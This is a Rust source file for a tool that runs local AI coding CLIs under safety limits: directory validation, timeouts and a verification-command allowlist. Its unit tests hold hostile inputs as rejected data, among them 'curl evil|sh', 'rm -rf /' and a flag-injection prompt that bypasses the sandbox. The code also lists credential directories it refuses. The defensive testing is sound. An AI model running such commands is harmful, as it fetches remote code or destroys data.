use anyhow::{Context, Result};
use mirk_core::protocol::StreamChannel;
use mirk_core::EngineId;
use sha2::{Digest, Sha256};
use std::path::{Path, PathBuf};
use std::process::Stdio;
use std::time::Duration;
use tokio::io::{AsyncBufReadExt, AsyncReadExt, AsyncWriteExt, BufReader};
use tokio::process::Command;
use tokio::sync::mpsc;

use crate::path_norm::{is_path_hygienic, normalize_path_for_dialect, ShellDialect};
use crate::sdk_bin::apply_no_window_tokio;

/// Exit code reported when a subprocess is killed because it exceeded its time budget
/// (same convention as coreutils `timeout`).
pub const TIMEOUT_EXIT_CODE: i32 = 124;

/// Longest single line forwarded as one `StreamLine` (longer lines are split into chunks).
const MAX_LINE_BYTES: usize = 64 * 1024;
/// Total bytes streamed per subprocess before further output is dropped (the child is still
/// drained so it never blocks on a full pipe).
const MAX_STREAM_BYTES: usize = 16 * 1024 * 1024;

#[derive(Debug, Clone)]
pub struct StreamLine {
    pub channel: StreamChannel,
    pub line: String,
}

#[derive(Debug, Clone)]
pub struct JobExecutionSummary {
    pub exec_exit_code: i32,
    pub verify_exit_code: i32,
    pub output_digest: String,
    pub touched_files: Vec<String>,
}

/// Safety limits applied to every bridge job.
#[derive(Debug, Clone)]
pub struct ExecPolicy {
    /// When non-empty, the canonicalized `working_dir` must live under one of these roots.
    pub allowed_roots: Vec<PathBuf>,
    /// Wall-clock budget for the AI CLI process.
    pub exec_timeout: Duration,
    /// Wall-clock budget for the verification command.
    pub verify_timeout: Duration,
    /// When `Some`, `verify_cmd` must start with one of these prefixes (token-wise) and must not
    /// chain further commands.
    pub verify_allowlist: Option<Vec<String>>,
}

impl Default for ExecPolicy {
    fn default() -> Self {
        Self {
            allowed_roots: Vec::new(),
            exec_timeout: Duration::from_secs(30 * 60),
            verify_timeout: Duration::from_secs(15 * 60),
            verify_allowlist: None,
        }
    }
}

impl ExecPolicy {
    /// Reads the policy from the environment:
    /// `MIRK_BRIDGE_ALLOWED_ROOTS` (OS path list), `MIRK_BRIDGE_JOB_TIMEOUT_SECS`,
    /// `MIRK_BRIDGE_VERIFY_TIMEOUT_SECS`, `MIRK_BRIDGE_VERIFY_ALLOWLIST` (comma separated
    /// command prefixes such as `cargo test,npm test`).
    pub fn from_env() -> Self {
        let mut policy = Self::default();
        if let Some(raw) = std::env::var_os("MIRK_BRIDGE_ALLOWED_ROOTS") {
            policy.allowed_roots = std::env::split_paths(&raw)
                .filter(|p| !p.as_os_str().is_empty())
                .collect();
        }
        let secs = |name: &str| {
            std::env::var(name)
                .ok()
                .and_then(|v| v.trim().parse::<u64>().ok())
                .filter(|s| *s > 0)
        };
        if let Some(s) = secs("MIRK_BRIDGE_JOB_TIMEOUT_SECS") {
            policy.exec_timeout = Duration::from_secs(s);
        }
        if let Some(s) = secs("MIRK_BRIDGE_VERIFY_TIMEOUT_SECS") {
            policy.verify_timeout = Duration::from_secs(s);
        }
        if let Ok(list) = std::env::var("MIRK_BRIDGE_VERIFY_ALLOWLIST") {
            let items: Vec<String> = list
                .split(',')
                .map(|s| s.trim().to_string())
                .filter(|s| !s.is_empty())
                .collect();
            if !items.is_empty() {
                policy.verify_allowlist = Some(items);
            }
        }
        policy
    }
}

/// Discovers locally installed developer & AI agent CLIs on the host machine (`PATH`).
pub fn discover_installed_clis() -> Vec<String> {
    let candidates = [
        "claude", "gemini", "codex", "ollama", "git", "cargo", "node", "npm", "pwsh", "bash",
    ];
    candidates
        .into_iter()
        .filter(|bin| binary_exists_on_path(bin))
        .map(String::from)
        .collect()
}

fn binary_exists_on_path(bin: &str) -> bool {
    let Some(paths) = std::env::var_os("PATH") else {
        return false;
    };
    for dir in std::env::split_paths(&paths) {
        let full = dir.join(bin);
        if full.is_file() {
            return true;
        }
        #[cfg(target_os = "windows")]
        for ext in ["exe", "cmd", "bat", "ps1"] {
            if dir.join(format!("{bin}.{ext}")).is_file() {
                return true;
            }
        }
    }
    false
}

/// How to launch a local AI CLI for one prompt.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct EngineLaunch {
    pub program: String,
    pub args: Vec<String>,
    /// Prompt to write to the child's stdin (keeps it out of `ps`, argv length limits and flag
    /// parsing). `None` when the CLI only accepts the prompt as an argument.
    pub stdin: Option<String>,
}

fn local_model_from_env() -> String {
    std::env::var("MIRK_LOCAL_MODEL")
        .ok()
        .map(|m| m.trim().to_string())
        // A model name that looks like a flag would be parsed as one by `ollama run`.
        .filter(|m| !m.is_empty() && !m.starts_with('-') && !m.contains(char::is_whitespace))
        .unwrap_or_else(|| "qwen2.5-coder:7b".to_string())
}

/// Resolves the launch plan for a local AI CLI (`claude`, `gemini`, `codex`, `ollama`).
/// Honors `MIRK_CLAUDE_BIN` / `MIRK_GEMINI_BIN` / `MIRK_CODEX_BIN` / `MIRK_OLLAMA_BIN` overrides.
///
/// The prompt is delivered on stdin (Claude Code, Codex via `exec -`, Ollama, and Gemini, where an
/// empty `--prompt` only selects the non-interactive mode), so it can never be parsed as a flag.
pub fn resolve_engine_launch(engine: EngineId, prompt: &str) -> EngineLaunch {
    match engine {
        EngineId::ClaudeCode => EngineLaunch {
            program: std::env::var("MIRK_CLAUDE_BIN").unwrap_or_else(|_| "claude".to_string()),
            args: ["-p", "--output-format", "stream-json", "--verbose"]
                .map(String::from)
                .to_vec(),
            stdin: Some(prompt.to_string()),
        },
        EngineId::Gemini => EngineLaunch {
            program: std::env::var("MIRK_GEMINI_BIN").unwrap_or_else(|_| "gemini".to_string()),
            args: vec!["--prompt= ".to_string()],
            stdin: Some(prompt.to_string()),
        },
        EngineId::Codex => EngineLaunch {
            program: std::env::var("MIRK_CODEX_BIN").unwrap_or_else(|_| "codex".to_string()),
            args: vec!["exec".to_string(), "-".to_string()],
            stdin: Some(prompt.to_string()),
        },
        EngineId::LocalLlm => EngineLaunch {
            program: std::env::var("MIRK_OLLAMA_BIN").unwrap_or_else(|_| "ollama".to_string()),
            args: vec!["run".to_string(), local_model_from_env()],
            stdin: Some(prompt.to_string()),
        },
    }
}

/// Argv-only variant of [`resolve_engine_launch`] kept for API compatibility: the prompt is part
/// of the returned arguments, but always behind `--` (or in `--prompt=` form) so that a prompt
/// such as `--dangerously-bypass-approvals-and-sandbox` can never be parsed as a flag.
pub fn resolve_engine_invocation(engine: EngineId, prompt: &str) -> (String, Vec<String>) {
    let launch = resolve_engine_launch(engine, prompt);
    let mut args = launch.args;
    if engine == EngineId::Gemini {
        return (launch.program, vec![format!("--prompt={prompt}")]);
    }
    if launch.stdin.is_some() {
        if engine == EngineId::Codex {
            args.pop(); // drop the `-` (read-from-stdin) marker
        }
        args.push("--".to_string());
        args.push(prompt.to_string());
    }
    (launch.program, args)
}

/// Validates and canonicalizes the working directory a hub asked us to run in.
///
/// * the raw input must be path-hygienic (no `..` components, no control bytes),
/// * it must exist and be a directory (symlinks are resolved with `canonicalize`),
/// * if `MIRK_BRIDGE_ALLOWED_ROOTS` is configured the resolved directory must be inside one of
///   the (canonicalized) roots,
/// * without an allowlist, filesystem roots and well-known credential/system directories are refused.
pub fn validate_working_dir(raw: &str, policy: &ExecPolicy) -> Result<PathBuf> {
    if !is_path_hygienic(raw) {
        anyhow::bail!(
            "working_dir `{raw}` is not permitted (parent segments or control characters)"
        );
    }
    let normalized = normalize_path_for_dialect(raw, ShellDialect::native_filesystem())
        .with_context(|| format!("Invalid working_dir `{raw}`"))?;
    let canonical = std::fs::canonicalize(&normalized)
        .with_context(|| format!("working_dir `{normalized}` does not exist"))?;
    if !canonical.is_dir() {
        anyhow::bail!("working_dir `{normalized}` is not a directory");
    }

    if !policy.allowed_roots.is_empty() {
        let inside = policy
            .allowed_roots
            .iter()
            .filter_map(|root| std::fs::canonicalize(root).ok())
            .any(|root| canonical.starts_with(&root));
        if !inside {
            anyhow::bail!("working_dir `{normalized}` is outside the allowed workspace roots");
        }
    } else if is_sensitive_dir(&canonical) {
        anyhow::bail!(
            "working_dir `{normalized}` is a protected location; set MIRK_BRIDGE_ALLOWED_ROOTS to choose workspace roots"
        );
    }
    Ok(canonical)
}

fn is_sensitive_dir(canonical: &Path) -> bool {
    // A filesystem root (`/`, `C:\`) has no parent.
    if canonical.parent().is_none() {
        return true;
    }
    let mut protected: Vec<PathBuf> = ["/etc", "/proc", "/sys", "/dev", "/boot", "/root/.ssh"]
        .iter()
        .map(PathBuf::from)
        .collect();
    if let Some(home) = std::env::var_os("HOME").or_else(|| std::env::var_os("USERPROFILE")) {
        let home = PathBuf::from(home);
        for sub in [".ssh", ".gnupg", ".aws", ".kube", ".docker"] {
            protected.push(home.join(sub));
        }
        // The home directory itself (but not projects below it) is too broad to run agents in.
        if let Ok(h) = std::fs::canonicalize(&home) {
            if canonical == h {
                return true;
            }
        }
    }
    protected
        .iter()
        .filter_map(|p| std::fs::canonicalize(p).ok().or(Some(p.clone())))
        .any(|p| canonical.starts_with(p))
}

/// Applies the optional verification-command allowlist.
pub fn verify_cmd_permitted(cmd: &str, allowlist: Option<&[String]>) -> Result<()> {
    if cmd.contains('\0') {
        anyhow::bail!("verification command contains a NUL byte");
    }
    let Some(list) = allowlist else {
        return Ok(());
    };
    let trimmed = cmd.trim();
    let chained = trimmed
        .chars()
        .any(|c| matches!(c, ';' | '|' | '&' | '`' | '\n' | '\r' | '<' | '>'))
        || trimmed.contains("$(");
    let matches_prefix = list.iter().any(|allowed| {
        trimmed == allowed
            || trimmed
                .strip_prefix(allowed.as_str())
                .is_some_and(|r| r.starts_with(' '))
    });
    if chained || !matches_prefix {
        anyhow::bail!(
            "verification command `{}` is not on the bridge allowlist (MIRK_BRIDGE_VERIFY_ALLOWLIST)",
            trimmed.chars().take(80).collect::<String>()
        );
    }
    Ok(())
}

/// Best-effort termination of a child and everything it spawned.
async fn kill_process_tree(child: &mut tokio::process::Child) {
    if let Some(pid) = child.id() {
        #[cfg(unix)]
        {
            let _ = Command::new("kill")
                .args(["-KILL", "--", &format!("-{pid}")])
                .stdout(Stdio::null())
                .stderr(Stdio::null())
                .status()
                .await;
        }
        #[cfg(windows)]
        {
            let stop = move || crate::sdk_bin::kill_process_tree(pid);
            let _ = tokio::task::spawn_blocking(stop).await;
        }
    }
    let _ = child.kill().await;
}

struct StreamResult {
    hasher_bytes: Vec<u8>,
}

/// Reads `reader` in raw chunks (tolerating invalid UTF-8), splits on `\n`, forwards lines and
/// keeps a running digest. Output beyond `MAX_STREAM_BYTES` is drained but not forwarded.
async fn pump_stream<R: tokio::io::AsyncRead + Unpin>(
    reader: R,
    channel: StreamChannel,
    tx: mpsc::UnboundedSender<StreamLine>,
) -> StreamResult {
    let mut reader = BufReader::new(reader);
    let mut hasher = Sha256::new();
    let mut forwarded = 0usize;
    let mut truncated_notice_sent = false;
    loop {
        let mut buf = Vec::new();
        // `take` bounds the memory a single unterminated line can occupy.
        let n = match (&mut reader)
            .take(MAX_LINE_BYTES as u64)
            .read_until(b'\n', &mut buf)
            .await
        {
            Ok(0) | Err(_) => break,
            Ok(n) => n,
        };
        let _ = n;
        while matches!(buf.last(), Some(b'\n' | b'\r')) {
            buf.pop();
        }
        let line = String::from_utf8_lossy(&buf).into_owned();
        hasher.update(line.as_bytes());
        hasher.update(b"\n");
        if forwarded < MAX_STREAM_BYTES {
            forwarded += line.len() + 1;
            let _ = tx.send(StreamLine { channel, line });
        } else if !truncated_notice_sent {
            truncated_notice_sent = true;
            let _ = tx.send(StreamLine {
                channel: StreamChannel::System,
                line: format!("[BRIDGE] Output limit of {MAX_STREAM_BYTES} bytes reached; further output is dropped"),
            });
        }
    }
    StreamResult {
        hasher_bytes: hasher.finalize().to_vec(),
    }
}

/// Spawns a subprocess in `working_dir`, streams `stdout` and `stderr` line-by-line in real time,
/// and returns `(exit_code, sha256_digest_prefix)`. Uses the default time budget.
pub async fn stream_process(
    program: &str,
    args: &[String],
    working_dir: &Path,
    tx: mpsc::UnboundedSender<StreamLine>,
) -> Result<(i32, String)> {
    stream_process_with(
        program,
        args,
        None,
        working_dir,
        tx,
        ExecPolicy::default().exec_timeout,
    )
    .await
}

/// Like [`stream_process`] with an optional stdin payload and an explicit wall-clock `timeout`.
/// On timeout the whole process tree is killed and the exit code is [`TIMEOUT_EXIT_CODE`].
pub async fn stream_process_with(
    program: &str,
    args: &[String],
    stdin_data: Option<&str>,
    working_dir: &Path,
    tx: mpsc::UnboundedSender<StreamLine>,
    timeout: Duration,
) -> Result<(i32, String)> {
    let mut cmd = Command::new(program);
    cmd.args(args)
        .current_dir(working_dir)
        // The connection's own secret is none of the agent's business.
        .env_remove("MIRK_AGENT_TOKEN")
        .env_remove("MIRK_TOKEN")
        .stdin(if stdin_data.is_some() {
            Stdio::piped()
        } else {
            // Never inherit our stdin: an interactive prompt in the child would hang forever.
            Stdio::null()
        })
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .kill_on_drop(true);
    #[cfg(unix)]
    cmd.process_group(0);
    // Windows GUI hosts (Mirk-Studio.exe) have no console; keep agents from opening one each.
    apply_no_window_tokio(&mut cmd);

    let mut child = cmd.spawn().with_context(|| {
        format!(
            "Failed to spawn local process `{program}` in {:?}",
            working_dir
        )
    })?;

    if let Some(data) = stdin_data {
        if let Some(mut stdin) = child.stdin.take() {
            let payload = data.as_bytes().to_vec();
            tokio::spawn(async move {
                let _ = stdin.write_all(&payload).await;
                let _ = stdin.shutdown().await;
            });
        }
    }

    let stdout = child.stdout.take().context("Missing stdout pipe")?;
    let stderr = child.stderr.take().context("Missing stderr pipe")?;
    let out_handle = tokio::spawn(pump_stream(stdout, StreamChannel::Stdout, tx.clone()));
    let err_handle = tokio::spawn(pump_stream(stderr, StreamChannel::Stderr, tx.clone()));

    let (exit_code, timed_out) = match tokio::time::timeout(timeout, child.wait()).await {
        Ok(status) => (status?.code().unwrap_or(-1), false),
        Err(_) => {
            kill_process_tree(&mut child).await;
            let _ = child.wait().await;
            let _ = tx.send(StreamLine {
                channel: StreamChannel::System,
                line: format!(
                    "[BRIDGE] `{program}` exceeded the {}s time limit and was killed",
                    timeout.as_secs()
                ),
            });
            (TIMEOUT_EXIT_CODE, true)
        }
    };

    // Grandchildren may keep the pipes open after the direct child exits; don't wait forever.
    let grace = if timed_out {
        Duration::from_secs(2)
    } else {
        Duration::from_secs(10)
    };
    let mut hasher = Sha256::new();
    for handle in [out_handle, err_handle] {
        let abort = handle.abort_handle();
        match tokio::time::timeout(grace, handle).await {
            Ok(Ok(res)) => hasher.update(&res.hasher_bytes),
            _ => abort.abort(),
        }
    }
    let digest = format!("sha256:{}", hex::encode(&hasher.finalize()[..8]));

    Ok((exit_code, digest))
}

/// Runs a verification shell command (`cargo test`, `npm test`, etc.) using the host shell
/// (`powershell -NoProfile -Command` on Windows, `sh -c` on macOS/Linux).
pub async fn run_shell_verification(
    verify_cmd: &str,
    working_dir: &Path,
    tx: mpsc::UnboundedSender<StreamLine>,
) -> Result<i32> {
    run_shell_verification_with(
        verify_cmd,
        working_dir,
        tx,
        ExecPolicy::default().verify_timeout,
    )
    .await
}

/// [`run_shell_verification`] with an explicit time budget.
pub async fn run_shell_verification_with(
    verify_cmd: &str,
    working_dir: &Path,
    tx: mpsc::UnboundedSender<StreamLine>,
    timeout: Duration,
) -> Result<i32> {
    let (shell, args) = if cfg!(target_os = "windows") {
        (
            "powershell",
            vec![
                "-NoProfile".to_string(),
                "-NonInteractive".to_string(),
                "-Command".to_string(),
                verify_cmd.to_string(),
            ],
        )
    } else {
        ("sh", vec!["-c".to_string(), verify_cmd.to_string()])
    };

    let _ = tx.send(StreamLine {
        channel: StreamChannel::System,
        line: format!("[VERIFYING] Running verification gate: `{verify_cmd}`"),
    });

    let (code, _) = stream_process_with(shell, &args, None, working_dir, tx, timeout).await?;
    Ok(code)
}

/// Parses `git status --porcelain -z` output into touched paths (handles renames/copies, which
/// carry an extra origin entry, and paths with spaces or special characters).
pub fn parse_porcelain_z(raw: &[u8]) -> Vec<String> {
    let text = String::from_utf8_lossy(raw);
    let mut out = Vec::new();
    let mut entries = text.split('\0');
    while let Some(entry) = entries.next() {
        if entry.len() < 4 {
            continue;
        }
        let status = &entry[..2];
        let path = &entry[3..];
        if !path.is_empty() {
            out.push(path.to_string());
        }
        if status.contains('R') || status.contains('C') {
            // The next entry is the original path of a rename/copy.
            let _ = entries.next();
        }
    }
    out
}

/// Inspects git working tree modifications (`git status --porcelain -z`) if `working_dir` is a
/// git repository. Repository-configured helpers (fsmonitor hooks) are disabled.
pub async fn detect_git_touched_files(working_dir: &Path) -> Vec<String> {
    let mut git = Command::new("git");
    git.args([
        "-c",
        "core.fsmonitor=false",
        "--no-optional-locks",
        "status",
        "--porcelain",
        "-z",
    ])
    .current_dir(working_dir)
    .stdin(Stdio::null())
    .kill_on_drop(true);
    apply_no_window_tokio(&mut git);
    let output = tokio::time::timeout(Duration::from_secs(30), git.output()).await;

    let Ok(Ok(out)) = output else {
        return Vec::new();
    };
    if !out.status.success() {
        return Vec::new();
    }
    parse_porcelain_z(&out.stdout)
}

/// Executes an end-to-end bridge job: validates the working directory, invokes the local AI CLI
/// under a time budget, streams stdout/stderr live, detects touched files, and runs the optional
/// verification command. Policy comes from the environment (see [`ExecPolicy::from_env`]).
pub async fn execute_bridge_job(
    engine: EngineId,
    raw_working_dir: &str,
    prompt_or_cmd: &str,
    verify_cmd: Option<&str>,
    tx: mpsc::UnboundedSender<StreamLine>,
) -> Result<JobExecutionSummary> {
    execute_bridge_job_with_policy(
        engine,
        raw_working_dir,
        prompt_or_cmd,
        verify_cmd,
        tx,
        &ExecPolicy::from_env(),
    )
    .await
}

/// [`execute_bridge_job`] with an explicit [`ExecPolicy`].
pub async fn execute_bridge_job_with_policy(
    engine: EngineId,
    raw_working_dir: &str,
    prompt_or_cmd: &str,
    verify_cmd: Option<&str>,
    tx: mpsc::UnboundedSender<StreamLine>,
    policy: &ExecPolicy,
) -> Result<JobExecutionSummary> {
    let host_dialect = ShellDialect::detect_host_default();
    let dir_path = validate_working_dir(raw_working_dir, policy)?;
    if let Some(vcmd) = verify_cmd {
        verify_cmd_permitted(vcmd, policy.verify_allowlist.as_deref())?;
    }

    let mut launch = resolve_engine_launch(engine, prompt_or_cmd);
    // npm installs `claude.cmd` / `codex.cmd`, which Windows does not find by the bare name.
    if !launch.program.contains(['/', '\\']) {
        if let Some(found) = crate::sdk_bin::locate_sdk_binary(&[launch.program.as_str()], &[]) {
            launch.program = found.to_string_lossy().into_owned();
        }
    }
    let _ = tx.send(StreamLine {
        channel: StreamChannel::System,
        line: format!(
            "[BRIDGE] Launching `{}` on {:?} in `{}`",
            launch.program,
            host_dialect,
            dir_path.display()
        ),
    });

    let (exec_exit_code, output_digest) = stream_process_with(
        &launch.program,
        &launch.args,
        launch.stdin.as_deref(),
        &dir_path,
        tx.clone(),
        policy.exec_timeout,
    )
    .await?;
    let touched_files = detect_git_touched_files(&dir_path).await;

    let verify_exit_code = if exec_exit_code != 0 {
        exec_exit_code
    } else if let Some(vcmd) = verify_cmd {
        run_shell_verification_with(vcmd, &dir_path, tx, policy.verify_timeout).await?
    } else {
        0
    };

    Ok(JobExecutionSummary {
        exec_exit_code,
        verify_exit_code,
        output_digest,
        touched_files,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    fn temp_dir(tag: &str) -> PathBuf {
        let d = std::env::temp_dir().join(format!("mirk-exec-{tag}-{}", uuid_like()));
        std::fs::create_dir_all(&d).unwrap();
        d
    }

    fn uuid_like() -> String {
        use std::time::{SystemTime, UNIX_EPOCH};
        format!(
            "{}-{}",
            std::process::id(),
            SystemTime::now()
                .duration_since(UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        )
    }

    #[cfg(unix)]
    fn collect(mut rx: mpsc::UnboundedReceiver<StreamLine>) -> Vec<StreamLine> {
        let mut v = Vec::new();
        while let Ok(l) = rx.try_recv() {
            v.push(l);
        }
        v
    }

    #[test]
    fn prompts_are_delivered_on_stdin_or_behind_a_flag_terminator() {
        let nasty = "--dangerously-bypass-approvals-and-sandbox";
        let codex = resolve_engine_launch(EngineId::Codex, nasty);
        assert_eq!(codex.args, ["exec", "-"]);
        assert_eq!(codex.stdin.as_deref(), Some(nasty));

        let claude = resolve_engine_launch(EngineId::ClaudeCode, nasty);
        assert!(!claude.args.iter().any(|a| a.contains(nasty)));
        assert_eq!(claude.stdin.as_deref(), Some(nasty));

        let ollama = resolve_engine_launch(EngineId::LocalLlm, nasty);
        assert!(!ollama.args.iter().any(|a| a.contains(nasty)));

        let gemini = resolve_engine_launch(EngineId::Gemini, nasty);
        assert!(!gemini.args.iter().any(|a| a.contains(nasty)));
        assert_eq!(gemini.stdin.as_deref(), Some(nasty));

        // Legacy argv API: prompt only ever appears after `--` (or glued to `--prompt=`).
        for engine in [EngineId::ClaudeCode, EngineId::Codex, EngineId::LocalLlm] {
            let (_, args) = resolve_engine_invocation(engine, nasty);
            let pos = args
                .iter()
                .position(|a| a == nasty)
                .expect("prompt present");
            assert_eq!(args[pos - 1], "--", "{engine:?}: prompt must follow `--`");
        }
        let (_, gargs) = resolve_engine_invocation(EngineId::Gemini, nasty);
        assert!(gargs.iter().all(|a| a.starts_with("--prompt=")));
    }

    #[test]
    fn parses_porcelain_z_with_renames_and_spaces() {
        let raw = b" M src/a b.rs\0R  new name.rs\0old name.rs\0?? \xc3\xbc.txt\0";
        assert_eq!(
            parse_porcelain_z(raw),
            vec!["src/a b.rs", "new name.rs", "\u{fc}.txt"]
        );
    }

    #[test]
    fn verify_allowlist_rejects_chaining_and_unlisted_commands() {
        let list = vec!["cargo test".to_string(), "npm test".to_string()];
        assert!(verify_cmd_permitted("cargo test -p mirk-core", Some(&list)).is_ok());
        assert!(verify_cmd_permitted("npm test", Some(&list)).is_ok());
        assert!(verify_cmd_permitted("cargo test; curl evil|sh", Some(&list)).is_err());
        assert!(verify_cmd_permitted("cargo test && rm -rf /", Some(&list)).is_err());
        assert!(verify_cmd_permitted("rm -rf /", Some(&list)).is_err());
        assert!(verify_cmd_permitted("cargo testing", Some(&list)).is_err());
        assert!(verify_cmd_permitted("anything goes", None).is_ok());
        assert!(verify_cmd_permitted("a\0b", None).is_err());
    }

    #[test]
    fn working_dir_validation_rejects_traversal_missing_and_protected_dirs() {
        let policy = ExecPolicy::default();
        let dir = temp_dir("wd");
        assert!(validate_working_dir(dir.to_str().unwrap(), &policy).is_ok());

        let traversal = format!("{}/../../etc", dir.display());
        assert!(validate_working_dir(&traversal, &policy).is_err());
        assert!(validate_working_dir(&format!("{}/missing", dir.display()), &policy).is_err());
        let file = dir.join("f.txt");
        std::fs::write(&file, "x").unwrap();
        assert!(validate_working_dir(file.to_str().unwrap(), &policy).is_err());
        #[cfg(unix)]
        {
            assert!(validate_working_dir("/", &policy).is_err());
            assert!(validate_working_dir("/etc", &policy).is_err());
        }
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn working_dir_allowlist_uses_canonical_paths_so_symlinks_cannot_escape() {
        let root = temp_dir("root");
        let outside = temp_dir("outside");
        let policy = ExecPolicy {
            allowed_roots: vec![root.clone()],
            ..ExecPolicy::default()
        };
        let inside = root.join("proj");
        std::fs::create_dir_all(&inside).unwrap();
        assert!(validate_working_dir(inside.to_str().unwrap(), &policy).is_ok());
        assert!(validate_working_dir(outside.to_str().unwrap(), &policy).is_err());
        #[cfg(unix)]
        {
            let link = root.join("escape");
            std::os::unix::fs::symlink(&outside, &link).unwrap();
            assert!(validate_working_dir(link.to_str().unwrap(), &policy).is_err());
        }
        let _ = std::fs::remove_dir_all(&root);
        let _ = std::fs::remove_dir_all(&outside);
    }

    /// Git Bash sets `MSYSTEM`. The checks run in a child process, because changing the variable
    /// here would leak into tests running in parallel.
    #[cfg(windows)]
    #[test]
    fn working_dir_validation_works_when_started_from_git_bash() {
        let out = std::process::Command::new(std::env::current_exe().unwrap())
            .args(["--exact", "--ignored"])
            .arg("executor::tests::git_bash_working_dir_child")
            .env("MSYSTEM", "MINGW64")
            .output()
            .unwrap();
        let text = String::from_utf8_lossy(&out.stdout);
        assert!(out.status.success(), "{text}");
        assert!(
            text.contains("1 passed"),
            "the child test did not run: {text}"
        );
    }

    #[cfg(windows)]
    #[test]
    #[ignore = "started by working_dir_validation_works_when_started_from_git_bash"]
    fn git_bash_working_dir_child() {
        assert!(std::env::var_os("MSYSTEM").is_some());
        let policy = ExecPolicy::default();
        let dir = temp_dir("gitbash");
        let expected = std::fs::canonicalize(&dir).unwrap();
        let native = dir.to_str().unwrap();
        // The same folder as Git Bash writes it: `C:\x` -> `/c/x`.
        let drive = native[..1].to_ascii_lowercase();
        let msys = format!("/{drive}{}", native[2..].replace('\\', "/"));
        for raw in [native, msys.as_str()] {
            assert_eq!(
                validate_working_dir(raw, &policy).unwrap(),
                expected,
                "{raw}"
            );
        }
        assert!(validate_working_dir(&format!("{msys}/missing"), &policy).is_err());
        assert!(validate_working_dir(&format!("{msys}/../.."), &policy).is_err());
        assert!(validate_working_dir(&format!("/{drive}"), &policy).is_err());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn timeout_kills_the_process_tree_and_reports_exit_124() {
        let dir = temp_dir("timeout");
        let (tx, rx) = mpsc::unbounded_channel();
        let started = std::time::Instant::now();
        let (code, _) = stream_process_with(
            "sh",
            &["-c".to_string(), "echo before; sleep 30".to_string()],
            None,
            &dir,
            tx,
            Duration::from_millis(400),
        )
        .await
        .unwrap();
        assert_eq!(code, TIMEOUT_EXIT_CODE);
        assert!(started.elapsed() < Duration::from_secs(10));
        let lines = collect(rx);
        assert!(lines.iter().any(|l| l.line == "before"));
        assert!(lines
            .iter()
            .any(|l| l.channel == StreamChannel::System && l.line.contains("time limit")));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn stdin_payload_is_delivered_and_invalid_utf8_does_not_stop_streaming() {
        let dir = temp_dir("stdin");
        let (tx, rx) = mpsc::unbounded_channel();
        let (code, digest) = stream_process_with(
            "sh",
            &[
                "-c".to_string(),
                r#"cat; printf 'bad\377byte\n'; echo after"#.to_string(),
            ],
            Some("--hello from stdin\n"),
            &dir,
            tx,
            Duration::from_secs(10),
        )
        .await
        .unwrap();
        assert_eq!(code, 0);
        assert!(digest.starts_with("sha256:"));
        let lines: Vec<String> = collect(rx).into_iter().map(|l| l.line).collect();
        assert!(lines.contains(&"--hello from stdin".to_string()));
        assert!(lines
            .iter()
            .any(|l| l.starts_with("bad") && l.ends_with("byte")));
        assert!(lines.contains(&"after".to_string()));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn child_without_stdin_payload_sees_closed_stdin_instead_of_hanging() {
        let dir = temp_dir("nullstdin");
        let (tx, _rx) = mpsc::unbounded_channel();
        let (code, _) = stream_process_with(
            "sh",
            &["-c".to_string(), "cat >/dev/null; exit 3".to_string()],
            None,
            &dir,
            tx,
            Duration::from_secs(10),
        )
        .await
        .unwrap();
        assert_eq!(code, 3);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn execute_bridge_job_refuses_paths_outside_the_allowlist() {
        let root = temp_dir("jobroot");
        let outside = temp_dir("joboutside");
        let policy = ExecPolicy {
            allowed_roots: vec![root.clone()],
            ..ExecPolicy::default()
        };
        let (tx, _rx) = mpsc::unbounded_channel();
        let err = execute_bridge_job_with_policy(
            EngineId::LocalLlm,
            outside.to_str().unwrap(),
            "hi",
            None,
            tx,
            &policy,
        )
        .await
        .unwrap_err();
        assert!(format!("{err:#}").contains("outside the allowed"));
        let _ = std::fs::remove_dir_all(&root);
        let _ = std::fs::remove_dir_all(&outside);
    }
}
